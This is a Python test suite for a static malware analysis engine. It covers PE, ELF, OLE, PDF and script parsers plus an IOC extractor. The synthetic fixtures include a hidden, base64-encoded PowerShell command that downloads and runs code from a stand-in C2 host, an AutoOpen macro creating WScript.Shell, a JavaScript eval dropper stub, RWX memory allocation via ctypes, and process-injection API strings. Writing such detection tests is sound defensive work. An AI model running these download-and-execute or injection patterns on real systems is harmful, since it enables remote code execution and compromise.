"""Tests for Section B: PDF boundary isolation, PE inspection, ELF/OLE/script parsers, and IOC engine."""
from __future__ import annotations

import base64
import struct
import sys
import zlib
from pathlib import Path

BACKEND_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BACKEND_DIR))

from analyzers import ioc_engine, static_engine  # noqa: E402


def _build_minimal_pe(*, with_overlay: bytes = b"", timestamp: int = 0, security_size: int = 0, rwx: bool = True) -> bytes:
    """Build a valid minimal PE32 executable with 1 section (.text), optional security dir, and overlay."""
    dos_hdr = bytearray(64)
    dos_hdr[0:2] = b"MZ"
    struct.pack_into("<I", dos_hdr, 60, 0x80)  # e_lfanew = 0x80
    stub = b"\x00" * (0x80 - 64)

    # PE signature + COFF header (20 bytes)
    pe_sig = b"PE\x00\x00"
    coff = struct.pack("<HHIIIHH", 0x014C, 1, timestamp, 0, 0, 0xE0, 0x0102)

    # Optional header (PE32, 224 bytes = 0xE0)
    opt = bytearray(0xE0)
    struct.pack_into("<H", opt, 0, 0x010B)  # Magic PE32
    struct.pack_into("<I", opt, 16, 0x1000)  # AddressOfEntryPoint
    struct.pack_into("<I", opt, 28, 0x00400000)  # ImageBase
    struct.pack_into("<I", opt, 32, 0x1000)  # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x0200)  # FileAlignment
    struct.pack_into("<I", opt, 56, 0x3000)  # SizeOfImage
    struct.pack_into("<I", opt, 60, 0x0200)  # SizeOfHeaders
    struct.pack_into("<H", opt, 68, 3)  # Subsystem CONSOLE
    struct.pack_into("<H", opt, 70, 0x0140)  # ASLR + DEP
    struct.pack_into("<I", opt, 92, 16)  # NumberOfRvaAndSizes

    sec_raw_off = 0x0200
    sec_raw_sz = 0x0200
    if security_size > 0:
        sec_dir_off = sec_raw_off + sec_raw_sz
        # DataDirectory[4] is Security at offset 96 + 4*8 = 128
        struct.pack_into("<II", opt, 128, sec_dir_off, security_size)

    chars = 0x60000020 | (0x80000000 if rwx else 0)
    sec_hdr = struct.pack(
        "<8sIIIIIIHHI",
        b".text\x00\x00\x00",
        0x0400,       # VirtualSize
        0x1000,       # VirtualAddress
        sec_raw_sz,   # SizeOfRawData
        sec_raw_off,  # PointerToRawData
        0, 0, 0, 0,
        chars,
    )

    headers = bytes(dos_hdr) + stub + pe_sig + coff + bytes(opt) + sec_hdr
    pad = b"\x00" * (sec_raw_off - len(headers))
    code = (b"\x90\xc3" + b"VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00").ljust(sec_raw_sz, b"\x00")
    sec_blob = (b"\x30\x82\x01\x00" * ((security_size // 4) + 1))[:security_size] if security_size else b""
    return headers + pad + code + sec_blob + with_overlay


def test_pdf_object_boundary_isolation(tmp_path: Path) -> None:
    # Object 1 mentions /JavaScript; Object 2 is a benign compressed image/content stream right after it.
    # Strict obj..endobj scoping must NOT bleed /JavaScript from Object 1 into Object 2's stream dictionary.
    benign_stream = zlib.compress(b"BT /F1 12 Tf (Clean page prose) Tj ET")
    pdf_bytes = (
        b"%PDF-1.5\n"
        b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R /Note (ref) >>\nendobj\n"
        b"2 0 obj\n<< /Length " + str(len(benign_stream)).encode() + b" /Filter /FlateDecode >>\n"
        b"stream\n" + benign_stream + b"\nendstream\nendobj\n"
        b"xref\n0 3\n0000000000 65535 f \ntrailer\n<< /Size 3 /Root 1 0 R >>\nstartxref\n0\n%%EOF\n"
    )
    p = tmp_path / "isolated.pdf"
    p.write_bytes(pdf_bytes)
    res = static_engine.analyze(p)
    pdf = res["pdf"]
    assert pdf["is_pdf"] is True
    assert pdf["object_count"] == 2
    assert pdf["compressed_streams"]["total_excluded"] == 1
    assert pdf["primitives"] == {"/ObjStm": 0} or "/JavaScript" not in pdf["primitives"]

    # Now place /JavaScript strictly in Obj 1 and verify Obj 2 compressed stream is STILL excluded (not treated as JS stream)
    pdf_js_bytes = (
        b"%PDF-1.5\n"
        b"1 0 obj\n<< /Type /Catalog /JavaScript 3 0 R >>\nendobj\n"
        b"2 0 obj\n<< /Length " + str(len(benign_stream)).encode() + b" /Filter /FlateDecode >>\n"
        b"stream\n" + benign_stream + b"\nendstream\nendobj\n"
        b"xref\n0 3\ntrailer\n<< /Size 3 /Root 1 0 R >>\n%%EOF\n"
    )
    p2 = tmp_path / "obj_boundary.pdf"
    p2.write_bytes(pdf_js_bytes)
    res2 = static_engine.analyze(p2)
    assert res2["pdf"]["compressed_streams"]["total_excluded"] == 1
    assert res2["pdf"]["high_entropy_active_streams"] == []


def test_pe_expanded_features_and_api_separation(tmp_path: Path) -> None:
    overlay_payload = b"MZ" + b"\x90" * 300
    pe_bytes = _build_minimal_pe(with_overlay=overlay_payload, timestamp=0, security_size=64, rwx=True)
    p = tmp_path / "sample.exe"
    p.write_bytes(pe_bytes)

    res = static_engine.analyze(p)
    pe = res["pe"]
    assert pe["is_pe"] is True
    assert pe["has_overlay"] is True
    assert pe["overlay_size"] == len(overlay_payload)
    assert pe["overlay_embedded_executable"] is True
    assert pe["has_signature"] is True
    assert pe["signature_verified"] is False
    assert "NOT performed" in pe["signature_note"]
    assert any("TimeDateStamp == 0" in a for a in pe["timestamp_anomalies"])
    assert any("writable section" in a for a in pe["ep_anomalies"])

    # APIs were embedded as strings (not in IAT), so imported_apis must stay empty while string_apis captures them
    assert res["imported_apis"] == []
    str_names = {a["api"] for a in res["string_apis"]}
    assert {"VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"} <= str_names
    assert all(a["source"] == "extracted_string" for a in res["string_apis"])

    # Combination cluster must cite exact APIs & extracted_string source
    clusters = {c["name"]: c for c in res["api_combinations"]}
    assert "Process Injection Cluster" in clusters
    assert clusters["Process Injection Cluster"]["sources"] == ["extracted_string"]


def test_elf_parser_and_truncation_handling(tmp_path: Path) -> None:
    # Minimal valid ELF64 with PT_GNU_STACK (PF_X = executable stack) + 1 RWX .text section
    e_phoff = 64
    e_shoff = 64 + 56
    shstr_off = e_shoff + 4 * 64
    shstr = b"\x00.text\x00.shstrtab\x00"
    text_off = shstr_off + len(shstr)
    text_data = b"\x90" * 64 + b"ptrace\x00execve\x00"

    ehdr = struct.pack(
        "<16sHHIQQQIHHHHHH",
        b"\x7fELF\x02\x01\x01" + b"\x00" * 9,
        2, 0x3E, 1, 0x401000, e_phoff, e_shoff, 0, 64, 56, 1, 64, 3, 2,
    )
    phdr_stack = struct.pack("<IIQQQQQQ", 0x6474E551, 0x7, 0, 0, 0, 0, 0, 16)  # PF_R|PF_W|PF_X
    sh_null = struct.pack("<IIQQQQIIQQ", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
    sh_text = struct.pack("<IIQQQQIIQQ", 1, 1, 0x7, 0x401000, text_off, len(text_data), 0, 0, 16, 0)
    sh_str = struct.pack("<IIQQQQIIQQ", 7, 3, 0, 0, shstr_off, len(shstr), 0, 0, 1, 0)

    elf_p = tmp_path / "prog.elf"
    elf_p.write_bytes(ehdr + phdr_stack + sh_null + sh_text + sh_str + shstr + text_data)
    res = static_engine.analyze(elf_p)
    elf = res["elf"]
    assert elf["is_elf"] is True
    assert elf["elf_class"] == "ELF64"
    assert elf["nx_enabled"] is False
    assert elf["is_stripped"] is True
    assert any(s["symbol"] == "ptrace" for s in elf["suspicious_symbols"])

    # Truncated ELF must degrade gracefully
    bad_elf = tmp_path / "broken.elf"
    bad_elf.write_bytes(b"\x7fELF\x02\x01\x01\x00\x00")
    res_bad = static_engine.analyze(bad_elf)
    assert res_bad["elf"]["is_elf"] is True
    assert res_bad["elf"]["truncated"] is True


def test_ole_parser_and_malformed_handling(tmp_path: Path) -> None:
    # Build minimal 2-sector OLE2/CFB file: header (512B) + FAT sector (sec 0) + Directory sector (sec 1)
    hdr = bytearray(512)
    hdr[0:8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
    struct.pack_into("<H", hdr, 0x1E, 9)       # sector size = 512
    struct.pack_into("<I", hdr, 0x30, 1)       # first dir sector = 1
    for i in range(109):
        struct.pack_into("<I", hdr, 0x4C + i * 4, 0xFFFFFFFF)
    struct.pack_into("<I", hdr, 0x4C, 0)       # DIFAT[0] = sector 0 (FAT)

    # FAT sector (sector 0): sec 0 = FATSECT (0xFFFFFFFD), sec 1 = ENDOFCHAIN (0xFFFFFFFE)
    fat_sec = bytearray(b"\xff" * 512)
    struct.pack_into("<II", fat_sec, 0, 0xFFFFFFFD, 0xFFFFFFFE)

    # Directory sector (sector 1): Root Entry + VBA storage
    dir_sec = bytearray(512)

    def _dir_entry(name: str, obj_type: int) -> bytes:
        ent = bytearray(128)
        enc = (name + "\x00").encode("utf-16-le")
        ent[:len(enc)] = enc
        struct.pack_into("<H", ent, 64, len(enc))
        ent[66] = obj_type
        struct.pack_into("<I", ent, 116, 0xFFFFFFFE)
        return bytes(ent)

    dir_sec[0:128] = _dir_entry("Root Entry", 5)
    dir_sec[128:256] = _dir_entry("VBA", 1)
    trailing_macro_text = b"\nSub AutoOpen()\nCreateObject(\"WScript.Shell\")\nEnd Sub\n"

    ole_p = tmp_path / "macro.doc"
    ole_p.write_bytes(bytes(hdr) + bytes(fat_sec) + bytes(dir_sec) + trailing_macro_text)
    res = static_engine.analyze(ole_p)
    ole = res["ole"]
    assert ole["is_ole"] is True
    assert ole["has_vba_macros"] is True
    assert "AutoOpen" in ole["auto_exec_markers"]
    assert "WScript.Shell" in ole["suspicious_keywords"]

    # Truncated OLE must not crash
    bad_ole = tmp_path / "trunc.doc"
    bad_ole.write_bytes(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 40)
    res_bad = static_engine.analyze(bad_ole)
    assert res_bad["ole"]["is_ole"] is True
    assert res_bad["ole"]["truncated"] is True


def test_script_parsers_powershell_js_python(tmp_path: Path) -> None:
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://ps-c2.example.invalid/s2')"
    b64 = base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")
    ps1 = tmp_path / "stage.ps1"
    ps1.write_text(f"powershell.exe -NoP -W Hidden -EncodedCommand {b64}\n", encoding="utf-8")
    res_ps = static_engine.analyze(ps1)
    assert res_ps["script_analysis"]["language"] == "powershell"
    assert res_ps["script_analysis"]["decoded_command_count"] == 1
    assert any("ps-c2.example.invalid" in s for s in res_ps["extra_ioc_strings"])

    js = tmp_path / "dropper.js"
    js.write_text("var s = new ActiveXObject('WScript.Shell'); eval(String.fromCharCode(97,98));", encoding="utf-8")
    res_js = static_engine.analyze(js)
    assert res_js["script_analysis"]["language"] == "javascript"
    assert any(h["indicator"] == "WSH / ActiveX Automation" for h in res_js["script_indicators"])

    py = tmp_path / "loader.py"
    py.write_text("import marshal, ctypes\nctypes.windll.kernel32.VirtualAlloc(0, 64, 0x3000, 0x40)\n", encoding="utf-8")
    res_py = static_engine.analyze(py)
    assert res_py["script_analysis"]["language"] == "python"
    assert any(h["indicator"] == "Python Ctypes Memory/API" for h in res_py["script_indicators"])


def test_ioc_ipv6_defanged_normalization_and_attribution() -> None:
    samples = [
        "C2 primary: hxxps://cdn-telemetry[.]evil-drop[.]xyz[:]8443/stage2.bin",
        "IPv6 C2: 2001:db8:85a3::8a2e:370:7334 and defanged IPv4: 198[.]51[.]100[.]42",
        "Contact: operator[@]phish-domain(.)org",
        "Ignore invalid IPv6/timestamps: 12:34:56 ::1 fe80::1::2 and filenames svchost.exe kernel32.dll",
    ]
    detail = ioc_engine.extract_detailed(
        samples,
        default_source="extracted_strings",
        flagged_values=["https://cdn-telemetry.evil-drop.xyz:8443/stage2.bin"],
        confirmed_malicious=["198.51.100.42"],
    )
    iocs = detail["iocs"]
    assert "https://cdn-telemetry.evil-drop.xyz:8443/stage2.bin" in iocs["urls"]
    assert "2001:db8:85a3::8a2e:370:7334" in iocs["ipv6"]
    assert "198.51.100.42" in iocs["ipv4"]
    assert "operator@phish-domain.org" in iocs["emails"]
    assert "svchost.exe" not in iocs["domains"]
    assert "kernel32.dll" not in iocs["domains"]

    by_val = {r["value"]: r for r in detail["records"]}
    url_rec = by_val["https://cdn-telemetry.evil-drop.xyz:8443/stage2.bin"]
    assert url_rec["defanged"] is True
    assert "hxxps://" in url_rec["raw"]
    assert url_rec["classification"] == "flagged_suspicious"

    ip4_rec = by_val["198.51.100.42"]
    assert ip4_rec["defanged"] is True
    assert ip4_rec["classification"] == "confirmed_malicious"

    ip6_rec = by_val["2001:db8:85a3::8a2e:370:7334"]
    assert ip6_rec["classification"] == "extracted"
    assert ip6_rec["source"] == "extracted_strings"
